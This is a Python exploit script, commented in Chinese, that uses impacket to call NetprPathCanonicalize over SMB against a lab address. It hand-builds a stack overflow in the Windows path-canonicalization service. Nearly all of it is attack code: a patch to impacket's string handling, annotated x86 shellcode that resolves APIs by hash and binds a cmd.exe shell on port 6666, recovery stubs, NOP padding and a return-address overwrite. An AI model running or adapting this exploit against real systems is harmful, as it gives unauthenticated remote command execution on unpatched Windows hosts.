# ------------------------------------------------------------
# NetprPathCanonicalize —— 对 WSTR 打补丁（Prefix/PathName 的实际类型）
# ------------------------------------------------------------
from impacket.dcerpc.v5 import transport, srvs
from impacket.dcerpc.v5.dtypes import WSTR

_orig_wstr_setitem = WSTR.__setitem__
_hit = {"n": 0}


def _patched_wstr_setitem(self, key, value):
    if isinstance(value, str):
        _hit["n"] += 1
        if key == 'Data':
            self.fields['Length'] = len(value) * 2
            self.fields['MaximumLength'] = len(value) * 2
        self.fields[key] = value.encode('utf-16le', errors='surrogatepass')
    else:
        _orig_wstr_setitem(self, key, value)


WSTR.__setitem__ = _patched_wstr_setitem
print("[*] Patch installed on WSTR.__setitem__")

# ----------------------------------------------------------------------
# 连接参数
# ----------------------------------------------------------------------
target_ip = "192.168.56.101"
username = ""
password = ""

string_binding = rf"ncacn_np:{target_ip}[\pipe\browser]"
rpctransport = transport.DCERPCTransportFactory(string_binding)
rpctransport.set_dport(445)
rpctransport.set_credentials(username, password)

dce = rpctransport.get_dce_rpc()
dce.connect()
dce.bind(srvs.MSRPC_UUID_SRVS)


# // ========================================================
# // 1. 获取代码指针并巧借 API 哈希与字符串指令流经执行
# // ========================================================
# "\x8B\xC1"							//mov     eax, ecx                ; EAX = ECX (进入 Shellcode 时的代码基地址)
# "\x83\xC0\x05"						//add     eax, 5                  ; EAX += 5 (指向紧随其后的 8 字节目标 API 哈希表)
# "\x59"								//pop     ecx                     ; [哈希兼指令] 0x59 (LoadLibraryA 哈希): 弹出无关栈顶到 ECX
# "\x81\xC9\xD3\x62\x30\x20"			//or      ecx, 0x203062D3         ; [哈希兼指令] 包含 0x81(CreateProcessA), 0xC9(ExitProcess), 0xD3(WSAStartup), 0x62(WSASocketA), 0x30(bind), 0x20(listen)
# "\x41"								//inc     ecx                     ; [哈希兼指令] 0x41 (accept 哈希): 无害自增
# "\x43"								//inc     ebx                     ; [字符兼指令] 0x43 ('C'): 无害自增
# "\x4D"								//dec     ebp                     ; [字符兼指令] 0x4D ('M'): 无害自减
# "\x64\x99"							//cdq                             ; [字符兼指令] 0x64 ('d') 前缀 + 0x99 (cdq): 清零 EDX (因为 EAX 为正数)
# "\x96"								//xchg    esi, eax                ; ESI = EAX (ESI 指向哈希表首地址)
# "\x8D\x7E\xE8"						//lea     edi, [esi - 0x18]       ; EDI 指向解析出的 8 个函数指针存放数组 (预留 24 字节)

# // ========================================================
# // 2. 通过 PEB 查找 kernel32.dll 基地址
# // ========================================================
# "\x64\x8B\x5A\x30"					//mov     ebx, [fs:edx + 0x30]    ; EBX = PEB (进程环境块) 地址 (此时 EDX=0)
# "\x8B\x4B\x0C"						//mov     ecx, [ebx + 0x0C]       ; ECX = PEB->Ldr (PEB_LDR_DATA)
# "\x8B\x49\x1C"						//mov     ecx, [ecx + 0x1C]       ; ECX = InInitializationOrderModuleList (首节点为 ntdll.dll)
# "\x8B\x09"							//mov     ecx, [ecx]              ; ECX = 第二个节点 (kernel32.dll 的 LDR 节点)
# "\x8B\x69\x08"						//mov     ebp, [ecx + 0x08]       ; EBP = kernel32.dll 的加载基址 (DllBase)

# // ========================================================
# // 3. 栈上预留工作区并构造 "ws2_32\0" 模块名参数
# // ========================================================
# "\xB6\x07"							//mov     dh, 0x07                ; EDX = 0x0700 (1792 字节)
# "\x2B\xE2"							//sub     esp, edx                ; 在栈上开辟 1792 字节工作缓冲区
# "\x66\xBA\x33\x32"					//mov     dx, 0x3233              ; "32"
# "\x52"								//push    edx                     ; 压入 "32\0\0"
# "\x68\x77\x73\x32\x5F"				//push    0x5F327377              ; 压入 "ws2_" -> 栈中拼成完整字符串 "ws2_32\0"
# "\x54"								//push    esp                     ; 压入 lpLibFileName: 指向 "ws2_32" 字符串的指针

# // ========================================================
# // 4. API 动态哈希定位循环 (EAT 导出表解析)
# // ========================================================
# //loc_resolve_api:
# "\xAC"								//lodsb                           ; AL = [ESI], ESI++ (读取一个目标 API 单字节哈希值)
# "\x3C\xD3"							//cmp     al, 0xD3                ; 是否已定位到 WSAStartup (0xD3)？
# "\x75\x06"							//jne     loc_find_export         ; 否，直接在当前模块 (kernel32) 中查找导出函数
# "\x95"								//xchg    ebp, eax                ; 是，备份基址并让 EAX = kernel32 基址
# "\xFF\x57\xF4"						//call    dword [edi - 0x0C]      ; 调用已解析的 LoadLibraryA("ws2_32") 加载网络库
# "\x95"								//xchg    ebp, eax                ; EBP = ws2_32.dll 基地址 (后续转为在 ws2_32 中查找 API)
# "\x57"								//push    edi                     ; 保存 EDI (ws2_32 函数指针表起始位置，供后续 pop esi 使用)

# //loc_find_export:
# "\x60"								//pushad                          ; 保存所有通用寄存器
# "\x8B\x45\x3C"						//mov     eax, [ebp + 0x3C]       ; EAX = DOS 头中的 e_lfanew (PE 签名偏移)
# "\x8B\x4C\x28\x78"					//mov     ecx, [ebp + eax + 0x78] ; ECX = 导出表目录 RVA
# "\x03\xCD"							//add     ecx, ebp                ; ECX = 导出表结构体 VA (IMAGE_EXPORT_DIRECTORY)
# "\x8B\x59\x20"						//mov     ebx, [ecx + 0x20]       ; EBX = AddressOfNames RVA (函数名指针表)
# "\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfNames VA
# "\x33\xFF"							//xor     edi, edi                ; EDI = 导出函数名索引 (从 0 开始)

# //loc_name_next:
# "\x47"								//inc     edi                     ; EDI++ (遍历下一个函数名)
# "\x8B\x34\xBB"						//mov     esi, [ebx + edi*4]      ; ESI = 函数名 RVA
# "\x03\xF5"							//add     esi, ebp                ; ESI = 函数名字符串 VA 指针
# "\x99"								//cdq                             ; EDX = 0 (哈希累加器清零)

# //loc_hash_char:
# "\xAC"								//lodsb                           ; AL = [ESI], ESI++ (取函数名字符)
# "\x34\x71"							//xor     al, 0x71                ; AL ^= 0x71 (异或混淆)
# "\x2A\xD0"							//sub     dl, al                  ; DL -= AL (累减计算哈希值)
# "\x3C\x71"							//cmp     al, 0x71                ; 检查原字符是否为 '\0' (0x00 ^ 0x71 = 0x71)
# "\x75\xF7"							//jne     loc_hash_char           ; 未到字符串末尾，继续哈希计算
# "\x3A\x54\x24\x1C"					//cmp     dl, [esp + 0x1C]        ; 比较计算出的哈希 DL 与目标哈希 (pushad 中的 EAX 备份)
# "\x75\xEA"							//jne     loc_name_next           ; 不匹配，查找下一个导出函数

# // 匹配成功，根据序号获取虚拟地址 (VA)
# "\x8B\x59\x24"						//mov     ebx, [ecx + 0x24]       ; EBX = AddressOfNameOrdinals RVA
# "\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfNameOrdinals VA (序号表)
# "\x66\x8B\x3C\x7B"					//mov     di, [ebx + edi*2]       ; DI = 目标函数的导出序号
# "\x8B\x59\x1C"						//mov     ebx, [ecx + 0x1C]       ; EBX = AddressOfFunctions RVA
# "\x03\xDD"							//add     ebx, ebp                ; EBX = AddressOfFunctions VA (地址表)
# "\x03\x2C\xBB"						//add     ebp, [ebx + edi*4]      ; EBP = 函数 RVA + 模块基址 = 函数实际虚拟地址 VA
# "\x95"								//xchg    ebp, eax                ; EAX = 函数真实地址
# "\x5F"								//pop     edi                     ; 弹出暂存的 EDI
# "\xAB"								//stosd                           ; [EDI] = EAX, EDI += 4 (将函数地址存入数组)
# "\x57"								//push    edi                     ; 将递增后的 EDI 压回栈顶供 popad 恢复
# "\x61"								//popad                           ; 恢复所有寄存器 (EDI 包含更新后的写入指针)
# "\x3B\xF7"							//cmp     esi, edi                ; 是否完成所有 8 个 API 解析 (24 字节差距收敛归零)？
# "\x75\xB4"							//jne     loc_resolve_api         ; 未完成，继续循环解析下一个 API

# // ========================================================
# // 5. 初始化 Winsock 并创建套接字
# // ========================================================
# "\x5E"								//pop     esi                     ; ESI = 步骤 4 中压入的 ws2_32 API 表起始地址
# "\x54"								//push    esp                     ; 压入 lpWSAData (指向栈上缓冲区)
# "\x6A\x02"							//push    2                       ; 压入 wVersionRequested = 2
# "\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (取出 WSAStartup 指针)
# "\xFF\xD0"							//call    eax                     ; 调用 WSAStartup(0x02, &wsadata)
# "\x88\x46\x13"						//mov     byte ptr [esi + 0x13], al; 在 "cmd" 字符串末尾写入 '\0' (AL=0, 构成 "cmd\0")
# "\x8D\x48\x30"						//lea     ecx, [eax + 0x30]       ; ECX = 0x30 (清零 48*4 = 192 字节，准备 STARTUPINFO)
# "\x8B\xFC"							//mov     edi, esp                ; EDI = ESP
# "\xF3\xAB"							//rep stosd                       ; memset(esp, 0, 192): 将栈结构体区域全部清零
# "\x40"								//inc     eax                     ; EAX = 1 (SOCK_STREAM)
# "\x50"								//push    eax                     ; 压入 type = SOCK_STREAM (1)
# "\x40"								//inc     eax                     ; EAX = 2 (AF_INET)
# "\x50"								//push    eax                     ; 压入 af = AF_INET (2) (其余参数由栈上的 0 填充)
# "\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (取出 WSASocketA 指针)
# "\xFF\xD0"							//call    eax                     ; 调用 WSASocketA(AF_INET, SOCK_STREAM, 0, NULL, 0, 0)
# "\x95"								//xchg    ebp, eax                ; EBP = 服务端 Socket 句柄

# // ========================================================
# // 6. 绑定端口 6666、开启监听并等待客户端连接
# // ========================================================
# "\xB8\x02\xFF\x1A\x0A"				//mov     eax, 0x0A1AFF02         ; 准备 sockaddr_in 结构数据: 端口 1A 0A, 协议族 02
# "\x32\xE4"							//xor     ah, ah                  ; 清零 AH -> EAX = 0x0A1A0002 (sin_port=0x1A0A即6666, sin_family=AF_INET)
# "\x50"								//push    eax                     ; 压入 sockaddr_in (sin_addr 借用栈上已清零的 0.0.0.0 INADDR_ANY)
# "\x54"								//push    esp                     ; 压入 name 参数: 指向 sockaddr_in 结构体的指针

# //loc_socket_loop (巧妙复用调用 bind -> listen -> accept):
# "\x55"								//push    ebp                     ; 压入套接字句柄 s
# "\xAD"								//lodsd                           ; EAX = [ESI], ESI += 4 (依次读取 bind -> listen -> accept 指针)
# "\xFF\xD0"							//call    eax                     ; 执行 bind(s, ...) / listen(s, ...) / accept(s, ...)
# "\x85\xC0"							//test    eax, eax                ; 测试返回值: bind 和 listen 成功返回 0；accept 成功返回非零客户端 Socket
# "\x74\xF8"							//je      loc_socket_loop         ; 返回值为 0 则继续调用下一个函数 (bind -> listen -> accept)

# // ========================================================
# // 7. 重定向标准输入/输出/错误并启动 cmd.exe 绑定 Shell
# // ========================================================
# "\xFE\x44\x24\x2D"					//inc     byte ptr [esp + 0x2D]   ; STARTUPINFO.dwFlags |= STARTF_USESTDHANDLES (设置 0x00000100)
# "\x83\xEF\x6C"						//sub     edi, 0x6C               ; EDI 重新定位至 STARTUPINFO 中的标准句柄字段
# "\xAB"								//stosd                           ; STARTUPINFO.hStdError  = 客户端套接字 (EAX)
# "\xAB"								//stosd                           ; STARTUPINFO.hStdOutput = 客户端套接字 (EAX)
# "\xAB"								//stosd                           ; STARTUPINFO.hStdInput  = 客户端套接字 (EAX)
# "\x58"								//pop     eax                     ; EAX = 0 (用于压入 NULL 参数)
# "\x54"								//push    esp                     ; 压入 lpProcessInformation (指向 PROCESS_INFORMATION 缓冲区)
# "\x54"								//push    esp                     ; 压入 lpStartupInfo (指向配置好的 STARTUPINFO 结构体)
# "\x50"								//push    eax                     ; 压入 lpCurrentDirectory = NULL
# "\x50"								//push    eax                     ; 压入 lpEnvironment = NULL
# "\x50"								//push    eax                     ; 压入 dwCreationFlags = 0
# "\x54"								//push    esp                     ; 压入 bInheritHandles = TRUE (指向栈有效地址，非零即为 TRUE)
# "\x50"								//push    eax                     ; 压入 lpThreadAttributes = NULL
# "\x50"								//push    eax                     ; 压入 lpProcessAttributes = NULL
# "\x56"								//push    esi                     ; 压入 lpCommandLine: 指向前面构造好的 "cmd\0" 字符串
# "\x50"								//push    eax                     ; 压入 lpApplicationName = NULL
# "\xFF\x56\xE4"						//call    dword [esi - 0x1C]      ; 调用 CreateProcessA(NULL, "cmd", ..., &si, &pi)
# "\xFF\x56\xE8"						//call    dword [esi - 0x18]      ; 调用 ExitProcess(0) 退出当前进程
#
#
#
#以下主要是防止进程奔溃，让进程回到正常状态
# ; ---- 1. 替代 lea ebp, [esp + 0x6CC] ----
# xor ebp, ebp                    ; 31 ED
# mov bp, 0x6CC                   ; 66 BD CC 06    (16 位立即数,无 00)
# add ebp, esp                    ; 01 E5

# ; ---- 2. 用 ecx 作基址,避免 [ebp] 的 00 ----
# mov ecx, ebp                    ; 89 E9
# lea eax, [ecx + 0x28]           ; 8D 41 28
# mov [ecx], eax                  ; 89 01
# mov dword ptr [ecx + 0x04], 0x75104F4E
#                                 ; C7 41 04 4E 4F 50 75

# ; ---- 3. 替代 leave + ret 14 ----
# leave                           ; C9
# pop eax                         ; 58
# add esp, 0x14                   ; 83 C4 14
# jmp eax                         ; FF E0
# ; 或者: push eax / ret

# 注意：\uDB33 对应字节 33 DB（UTF-16LE 低字节在前）
shellcode = (
    "\uC18B\uC083\u5905\uC981\u62D3\u2030\u4341\u644D\u9699\u7E8D"
    "\u64E8\u5A8B\u8B30\u0C4B\u498B\u8B1C\u8B09\u0869\u07B6\uE22B"
    "\uBA66\u3233\u6852\u7377\u5F32\uAC54\uD33C\u0675\uFF95\uF457"
    "\u5795\u8B60\u3C45\u4C8B\u7828\uCD03\u598B\u0320\u33DD\u47FF"
    "\u348B\u03BB\u99F5\u34AC\u2A71\u3CD0\u7571\u3AF7\u2454\u751C"
    "\u8BEA\u2459\uDD03\u8B66\u7B3C\u598B\u031C\u03DD\uBB2C\u5F95"
    "\u57AB\u3B61\u75F7\u5EB4\u6A54\uAD02\uD0FF\u4688\u8D13\u3048"
    "\uFC8B\uABF3\u5040\u5040\uFFAD\u95D0\u02B8\u1AFF\u320A\u50E4"
    "\u5554\uFFAD\u85D0\u74C0\uFEF8\u2444\u832D\u6CEF\uABAB\u58AB"
    "\u5454\u5050\u5450\u5050\u5056\u56FF\u31E4\u66ed\uccbd\u0106"
    "\u89e5\u8de9\u2841\u0189\u41c7\u4e04\u104f\uc975\u8358\u14c4\ue0ff"
)
pathName = "\u9090" * 364 + "\u751a\u7511\u0000"

prefix = shellcode + "\u9090" * int((320 - len(shellcode) * 2) / 2 - 1) + "\u0000"

try:
    resp = srvs.hNetprPathCanonicalize(
        dce,
        pathName=pathName,
        prefix=prefix,
        outbufLen=1056,
        pathType=1,
        flags=0,
    )
    print("[*] Patch hit count:", _hit["n"])  # 应 > 0
    raw_out = b"".join(resp["Outbuf"])
    print("Canonicalized Path:",
          raw_out.decode("utf-16le", errors="surrogatepass").rstrip("\x00"))
    print("PathType:", hex(resp["PathType"]))
except Exception as e:
    print("[!] Call failed:", type(e).__name__, e)
    print("[*] Patch hit count:", _hit["n"])
finally:
    dce.disconnect()